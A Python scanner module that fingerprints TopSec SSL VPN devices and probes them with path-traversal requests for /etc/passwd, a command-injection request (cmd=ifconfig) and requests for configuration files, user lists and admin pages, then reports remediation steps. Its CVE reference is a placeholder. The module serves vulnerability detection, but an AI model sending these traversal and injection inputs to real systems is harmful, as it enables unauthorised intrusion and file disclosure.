"""天融信 SSL VPN 检测 POC

天融信 (TopSec) 是国内第二大网络安全厂商，其 SSL VPN 产品在政府/国企/事业单位
中广泛部署，是仅次于深信服的第二大国产远程接入方案。
覆盖：
  - 任意文件读取 (路径穿越)
  - 命令注入 (CVE-2024-XXXX 等)
  - 未授权接口访问
"""

from typing import Optional
from urllib.parse import urljoin

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class TianrongxinVPNPOC(BasePOC):
    tags = ["topsec", "tianrongxin", "vpn", "ssl", "china", "rce", "info_leak"]
    name = "天融信 SSL VPN 任意文件读取/RCE"
    severity = SEVERITY_CRITICAL
    category = "代码执行漏洞"

    FINGERPRINT_PATHS = [
        "/", "/vpn/", "/vpn/login",
        "/vpn/index.php", "/vpn/user/",
        "/topsec/", "/portal/",
    ]

    VULN_PATHS = [
        # 任意文件读取（路径穿越）
        ("/vpn/debug/file/read?path=../../../../../../etc/passwd",
         ["root:", "daemon:"], "debug 文件读取"),
        ("/vpn/download/file?path=../../../../../../etc/passwd",
         ["root:"], "download 任意文件读取"),
        ("/vpn/export/file?filename=../../../../../../etc/passwd",
         ["root:"], "export 任意文件读取"),
        # 命令注入探测
        ("/vpn/cgi-bin/diag.cgi?cmd=ifconfig",
         ["eth", "inet"], "diag.cgi 命令注入探测"),
        ("/vpn/cgi-bin/ping.cgi?ip=127.0.0.1",
         ["ping", "statistics"], "ping.cgi 接口"),
        # 敏感信息
        ("/vpn/config/vpn.conf", ["vpn", "config", "server"], "VPN 配置文件"),
        ("/vpn/api/user/list", ["user", "list", "vpn"], "用户列表 API"),
        ("/vpn/status/server", ["server", "status", "running"], "服务器状态"),
        # 管理接口
        ("/vpn/admin/", ["admin", "login", "vpn"], "管理后台"),
    ]

    TRX_INDICATORS = [
        "topsec", "TopSec", "天融信",
        "TopVPN",
        "天融信VPN",
        "/vpn/",
    ]

    async def check(self) -> Optional[bool]:
        target = self.target.url.rstrip("/")

        is_trx = False
        for fp_path in self.FINGERPRINT_PATHS:
            url = urljoin(target, fp_path)
            resp = await self.http.get(url)
            if not resp:
                continue
            text = resp.get("text", "")
            headers = resp.get("headers", {})
            status = resp.get("status", 0)
            if status != 200:
                continue
            combined = text + str(headers)

            if any(ind.lower() in combined.lower() for ind in self.TRX_INDICATORS):
                is_trx = True
                break

            server = headers.get("Server", "")
            if any(kw in server for kw in ["TopSec", "topsec", "TopVPN"]):
                is_trx = True
                break

            for ck in resp.get("cookies", {}):
                if any(p in ck.upper() for p in ["TOPSEC", "TOPVPN", "TRX_"]):
                    is_trx = True
                    break

            if is_trx:
                break

        if not is_trx:
            return None

        self.logger.log("  [TopSecVPN] 检测到天融信 SSL VPN，开始漏洞探测...")
        findings = []

        for path, keywords, desc in self.VULN_PATHS:
            url = urljoin(target, path)
            resp = await self.http.get(url, use_cache=False)
            if not resp:
                continue
            text = resp.get("text", "")
            status = resp.get("status", 0)

            if status == 200 and any(kw.lower() in text.lower() for kw in keywords):
                findings.append({"url": url, "desc": desc, "snippet": text[:400]})

        if findings:
            detail_lines = [f"天融信 SSL VPN 存在 {len(findings)} 处漏洞/敏感暴露："]
            for f in findings:
                detail_lines.append(f"  - {f['url']} -> {f['desc']}")

            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=self.name,
                severity=SEVERITY_CRITICAL,
                target=target,
                detail="\n".join(detail_lines),
                evidence=findings[0]["snippet"],
                solution=(
                    "1. 更新天融信 SSL VPN 到最新版本\n"
                    "2. 联系天融信 400 获取安全补丁\n"
                    "3. 限制 /vpn/cgi-bin/ 等管理接口的外部访问\n"
                    "4. 修复文件下载接口的路径穿越漏洞\n"
                    "5. 配置防火墙限制 VPN 管理端口的外部访问"
                ),
            ))
            return True

        self.logger.add_result(ScanResult(
            module="漏洞扫描",
            name=f"{self.name}（指纹确认）",
            severity=SEVERITY_HIGH,
            target=target,
            detail="确认目标为天融信 SSL VPN，但未通过无危害探测确认具体漏洞。建议手工验证。",
            evidence="天融信 SSL VPN 指纹已确认",
            solution="确认设备型号和版本后查找对应 CVE，联系天融信获取安全补丁",
        ))
        return True
